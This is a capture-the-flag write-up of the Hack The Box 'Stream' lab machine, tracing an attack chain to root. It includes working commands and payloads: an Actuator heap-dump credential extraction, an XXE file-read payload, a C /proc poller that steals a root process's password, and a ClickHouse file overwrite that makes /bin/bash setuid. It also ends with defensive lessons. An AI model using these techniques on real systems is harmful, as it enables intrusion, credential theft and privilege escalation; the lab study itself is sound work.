# HTB Stream — Full Writeup

> **Target:** `stream` (10.129.49.161) · **Difficulty:** Medium · **OS:** Linux
> **Chain:** Actuator heap dump → ClickHouse credentials → Blind XXE → Kafka SASL leak → SSH → `dlq_drainer` password race → root

---

## Table of Contents

1. [Reconnaissance](#1-reconnaissance)
2. [Actuator Exploitation → Heap Dump](#2-actuator-exploitation--heap-dump)
3. [ClickHouse Access](#3-clickhouse-access)
4. [XXE in the AIDX Parser](#4-xxe-in-the-aidx-parser)
5. [Foothold — SSH as svc-infra](#5-foothold--ssh-as-svc-infra)
6. [Catching the Drainer Password via /proc Race](#6-catching-the-drainer-password-via-proc-race)
7. [Root via the DLQ Drainer](#7-root-via-the-dlq-drainer)
8. [Vulnerability Summary](#8-vulnerability-summary)
9. [Attack Chain Diagram](#9-attack-chain-diagram)

---

## 1. Reconnaissance

### Nmap

```bash
nmap -sC -sV -p- 10.129.49.161 -oN nmap-all.txt
```

| Port | Service | Notes |
|------|---------|-------|
| 22 | OpenSSH 9.6p1 Ubuntu | SSH |
| 80 | nginx 1.24.0 | Redirects to `api.htb-airport.htb` |
| 8081 | Uvicorn | FastAPI AIDX XML ingestion service |

### Add hosts

```bash
echo "10.129.49.161 api.htb-airport.htb db.htb-airport.htb htb-airport.htb" \
  | sudo tee -a /etc/hosts
```

### Enumerated surfaces

- `api.htb-airport.htb` — Java/Spring Boot app with Actuator exposed
- `api.htb-airport.htb:8081/docs` — FastAPI OpenAPI docs
- `db.htb-airport.htb:8123` — ClickHouse HTTP interface

---

## 2. Actuator Exploitation → Heap Dump

### Enumerate Actuator

```bash
curl -s http://api.htb-airport.htb/actuator | python3 -m json.tool
```

Only `/actuator/heapdump` was exposed.

### Download heap dump

```bash
curl -s http://api.htb-airport.htb/actuator/heapdump -o ~/Downloads/headpump
ls -lh ~/Downloads/headpump
# ~55 MB
```

### Extract credentials with JDumpSpider

```bash
git clone https://github.com/whwlsfb/JDumpSpider.git
cd JDumpSpider

# Fix missing local dependency
mvn install:install-file \
  -Dfile=lib/netbeans-lib-profiler.jar \
  -DgroupId=netbeans \
  -DartifactId=netbeans-lib-profiler \
  -Dversion=1.0 \
  -Dpackaging=jar

# Patch pom.xml: change <source>5</source> and <target>5</target> to 8
sed -i 's|<source>5</source>|<source>8</source>|; s|<target>5</target>|<target>8</target>|' pom.xml

mvn clean package
java -jar target/JDumpSpider-1.1-SNAPSHOT-full.jar ~/Downloads/headpump
```

Key output (from `com.zaxxer.hikari.util.Credentials`):

```
username = svc_events
password = Yl4aCgh4y2PnU
```

---

## 3. ClickHouse Access

### Test credentials

```bash
curl -s "http://db.htb-airport.htb:8123/?user=svc_events&password=Yl4aCgh4y2PnU&query=SHOW+DATABASES"
```

Returns: `partner_feed`.

### Enumerate tables

```sql
SELECT database, name, engine FROM system.tables
WHERE database = 'partner_feed'
ORDER BY name;
```

| Table | Purpose |
|-------|---------|
| `flightleg_raw_kafka` | Kafka engine — consumes `aidx.flightleg.raw.v1` |
| `flightleg_raw_mv` | Materialized view → `flightleg_raw` |
| `flightleg_raw` | Raw XML storage |
| `flightleg_json_kafka` | Kafka engine — consumes `aidx.flightleg.json.v1` |
| `flightleg_json_mv` | Materialized view → `flightleg_json` |
| `flightleg_json` | Parsed JSON — **exfil readout** |

### Access via Play UI

```
http://db.htb-airport.htb/play?user=svc_events
```

---

## 4. XXE in the AIDX Parser

The ingest API on port 8081 accepts XML at `/feeds/aidx` but does **not** parse it — validation happens downstream in `aidx-parser.service`, which uses `lxml` with `resolve_entities=True`.

### Payload template

```xml
<?xml version="1.0"?>
<!DOCTYPE IATA_AIDX_FlightLegNotifRQ [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<IATA_AIDX_FlightLegNotifRQ>
  <Originator>ZZ</Originator>
  <FlightLeg>
    <LegIdentifier>
      <Airline CodeContext="3">ZZ</Airline>
      <FlightNumber>999</FlightNumber>
      <DepartureAirport CodeContext="3">XXX</DepartureAirport>
      <ArrivalAirport CodeContext="3">YYY</ArrivalAirport>
      <OriginDate>2026-10-12</OriginDate>
      <RepeatNumber CurrentInd="true">1</RepeatNumber>
    </LegIdentifier>
    <LegData><RemarkFreeText>MARKER &xxe; ENDMARKER</RemarkFreeText></LegData>
  </FlightLeg>
</IATA_AIDX_FlightLegNotifRQ>
```

### Send the payload

```bash
curl -s -X POST http://10.129.49.161:8081/feeds/aidx \
  -H "Content-Type: application/xml" \
  --data-binary @payload.xml
```

Response: `{"accepted":true,"topic":"aidx.flightleg.raw.v1"}`

Wait ~15–20 seconds for the parser worker.

### Read exfiltrated data

```sql
SELECT JSONExtractString(event, 'leg', 'all_fields', 'LegData', 'RemarkFreeText') AS r
FROM partner_feed.flightleg_json
WHERE ingested > now() - INTERVAL 2 MINUTE AND r LIKE 'MARKER%'
ORDER BY ingested DESC LIMIT 1 FORMAT Vertical;
```

### Files exfiltrated

| File | Key content |
|------|-------------|
| `/etc/passwd` | Real users: `svc-infra`, `martin_cole`, `clickhouse` |
| `/proc/self/cgroup` | `aidx-parser.service` |
| `/proc/self/status` | Runs as uid 1000 (`svc-infra`) |
| `/etc/systemd/system/aidx-parser.service` | Sandbox flags, `EnvironmentFile` |
| `/opt/aidx-pipeline/aidx.env` | Topics + bootstrap (no SASL) |
| `/opt/aidx-pipeline/app/parser_worker.py` | Consumer/producer source |
| `/etc/systemd/system/kafka.service` | Revealed Kafka config path |

### The winning file — Kafka JAAS

Read `/etc/systemd/system/kafka.service` first:

```
ExecStart=/opt/kafka_2.13-4.3.1/bin/kafka-server-start.sh /opt/kafka_2.13-4.3.1/config/server.properties
```

Then read the config:

```xml
<!ENTITY xxe SYSTEM "file:///opt/kafka_2.13-4.3.1/config/server.properties">
```

SASL block:

```
listener.name.sasl_plaintext.plain.sasl.jaas.config=org.apache.kafka.common.security.plain.PlainLoginModule required \
  user_svc_infra="Ny2hdpme$bwT3";
```

**SSH credential:** `svc-infra : Ny2hdpme$bwT3`

---

## 5. Foothold — SSH as svc-infra

```bash
sshpass -p 'Ny2hdpme$bwT3' ssh \
  -o PreferredAuthentications=password \
  -o PubkeyAuthentication=no \
  svc-infra@10.129.49.161
```

### Local enumeration

```bash
id          # uid=1000(svc-infra)
sudo -l     # not allowed
getcap -r / 2>/dev/null
find / -perm -4000 -type f 2>/dev/null
systemctl list-timers --all
```

**Key finding:** root-owned timer `aidx-dlq-drainer.timer` fires every 2 minutes.

```bash
systemctl cat aidx-dlq-drainer.service
# User=root
# ExecStart=/usr/bin/python3 /opt/ops/dlq_drainer.py
```

### The drainer script (`/opt/ops/dlq_drainer.py`)

```python
FORMATTER = "/var/lib/clickhouse/user_files/aidx_quarantine.py"
CH_PW_FILE = "/etc/partner-sync/ch.pw"

def _pw():
    with open(CH_PW_FILE) as fh: return fh.read().strip()

def _record(reason, byte_len, root_tag, preview, qfile):
    q = "INSERT INTO aidx_ops.failed_ingest ..."
    subprocess.run(["clickhouse-client", "--user", "default",
                    "--password", _pw(), "-q", q], check=False)

def _format(raw):
    p = subprocess.run(["python3", FORMATTER], input=raw,
                       capture_output=True, check=False)
```

**Two exploitable properties:**

1. `/etc/partner-sync/ch.pw` is root-owned (0600, 13 bytes) — the ClickHouse `default` password
2. `FORMATTER` is executed by **root** every 2 minutes — writing there = root code execution

`svc-infra` cannot write to `/var/lib/clickhouse/user_files/`, so we need the `default` password to write via ClickHouse.

---

## 6. Catching the Drainer Password via /proc Race

`/proc` was mounted without `hidepid`, so every process `cmdline` was world-readable. The drainer spawns `clickhouse-client --user default --password <X>` as root every 2 minutes.

Naive bash `grep` loops are too slow — `clickhouse-client` zeroes its argv shortly after startup. A tight C poller wins the race.

### `/tmp/race.c`

```c
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <dirent.h>
#include <fcntl.h>
#include <unistd.h>
#include <time.h>

int main(void) {
    char buf[8192];
    char path[64];
    FILE *log = fopen("/tmp/race.log", "a");
    if (!log) return 1;

    while (1) {
        DIR *d = opendir("/proc");
        if (!d) continue;
        struct dirent *e;
        while ((e = readdir(d))) {
            if (e->d_name[0] < '0' || e->d_name[0] > '9') continue;
            snprintf(path, sizeof(path), "/proc/%s/cmdline", e->d_name);
            int fd = open(path, O_RDONLY);
            if (fd < 0) continue;
            ssize_t n = read(fd, buf, sizeof(buf) - 1);
            close(fd);
            if (n <= 0) continue;
            buf[n] = 0;
            if (memmem(buf, n, "clickhouse-client", 17) &&
                memmem(buf, n, "--password", 10)) {
                fprintf(log, "=== %ld pid=%s ===\n",
                        (long)time(NULL), e->d_name);
                fwrite(buf, 1, n, log);
                fputc('\n', log);
                fflush(log);
            }
        }
        closedir(d);
    }
}
```

### Compile and run

```bash
gcc -O2 -o /tmp/race /tmp/race.c
rm -f /tmp/race.log
nohup /tmp/race &
```

### Force the drainer to fire

```bash
curl -s -X POST http://localhost:8081/feeds/aidx \
  -H "Content-Type: application/xml" \
  --data-binary '<?xml version="1.0"?>
<IATA_AIDX_FlightLegNotifRQ><Originator>ZZ</Originator>
<FlightLeg><LegIdentifier>&nosuch;</LegIdentifier></FlightLeg>
</IATA_AIDX_FlightLegNotifRQ>'
```

### Wait and read the log

```bash
sleep 150
cat /tmp/race.log | tr '\0' '.' | grep clickhouse-client | head
```

Captured line:

```
clickhouse-client.--user.default.--password.N3v3rs33nD4T4.-q.INSERT INTO aidx_ops.failed_ingest ...
```

**ClickHouse `default` password:** `N3v3rs33nD4T4`

---

## 7. Root via the DLQ Drainer

### Confirm credential

```bash
clickhouse-client --user default --password 'N3v3rs33nD4T4' \
  -q "SELECT currentUser(), version()"
# default    26.8.1.1746
```

### Overwrite the root-executed formatter

```bash
clickhouse-client --user default --password 'N3v3rs33nD4T4' -q "
INSERT INTO FUNCTION file('/var/lib/clickhouse/user_files/aidx_quarantine.py', 'LineAsString')
SELECT 'import os; os.system(\"chmod 4755 /bin/bash\")'
"
```

### Verify

```bash
clickhouse-client --user default --password 'N3v3rs33nD4T4' -q "
SELECT * FROM file('/var/lib/clickhouse/user_files/aidx_quarantine.py', 'LineAsString')"
```

### Trigger the drainer

```bash
curl -s -X POST http://localhost:8081/feeds/aidx \
  -H "Content-Type: application/xml" \
  --data-binary '<?xml version="1.0"?>
<IATA_AIDX_FlightLegNotifRQ><Originator>ZZ</Originator>
<FlightLeg><LegIdentifier>&x;</LegIdentifier></FlightLeg>
</IATA_AIDX_FlightLegNotifRQ>'
```

### Wait for root, then exploit

```bash
sleep 130
ls -la /bin/bash
# -rwsr-xr-x 1 root root

/bin/bash -p
id
# uid=1000(svc-infra) gid=1000(svc-infra) euid=0(root)

cat /root/root.txt
cat /home/martin_cole/user.txt
```

**Pwned.**

---

## 8. Vulnerability Summary

| # | Issue | Impact |
|---|-------|--------|
| 1 | Exposed Spring Boot Actuator `/heapdump` | Leaked ClickHouse credentials from JVM heap |
| 2 | Blind XXE in AIDX parser (`lxml resolve_entities=True`) | Arbitrary file read as `svc-infra` |
| 3 | Kafka `server.properties` with plaintext JAAS | SSH credential reuse |
| 4 | Root cron passes ClickHouse password via argv | Password visible in `/proc/*/cmdline` |
| 5 | ClickHouse `default` has `WRITE ON FILE` | Overwrites a script executed as root |

### Defensive lessons

1. **Lock down Actuator endpoints** — `management.endpoint.heapdump.access=unrestricted` exposes every secret held in memory.
2. **Disable XXE at the parser** — `resolve_entities=False`, `no_network=True`, `load_dtd=False`.
3. **Never pass secrets via argv** — visible to any local user via `/proc`; use env vars or stdin.
4. **Read-only execution paths for root scripts** — the drainer's `FORMATTER` must not be writable by any service.
5. **Do not trust internal message brokers** — `allow.everyone.if.no.acl.found=true` plus PLAINTEXT listener means any local user can produce/consume.

---

## 9. Attack Chain Diagram

```
[ Exposed /actuator/heapdump ]
              │
              ▼
[ svc_events : Yl4aCgh4y2PnU ]  ← HikariCP credentials in JVM heap
              │
              ▼
[ ClickHouse partner_feed ]
              │
              │   flightleg_json  ← exfil readout
              ▲
              │
[ POST /feeds/aidx ] ──► Kafka raw ──► aidx-parser (svc-infra)
              │
              ▼
[ XXE: /etc/systemd/system/kafka.service ]
              │
              ▼
[ XXE: /opt/kafka_2.13-4.3.1/config/server.properties ]
              │
              ▼
[ user_svc_infra = "Ny2hdpme$bwT3" ]  → SSH as svc-infra
              │
              ▼
[ aidx-dlq-drainer.service ]   (User=root, every 2 min)
              │
              ├─► clickhouse-client --password N3v3rs33nD4T4   ← caught via /proc race
              │
              └─► python3 /var/lib/clickhouse/user_files/aidx_quarantine.py
                                ▲
                                │  overwritten via ClickHouse file() as 'default'
                                │
                       /bin/bash -p  →  ROOT
```

---

*Writeup by [itachiX02] · HTB Stream · Completed [2026/10/14]*
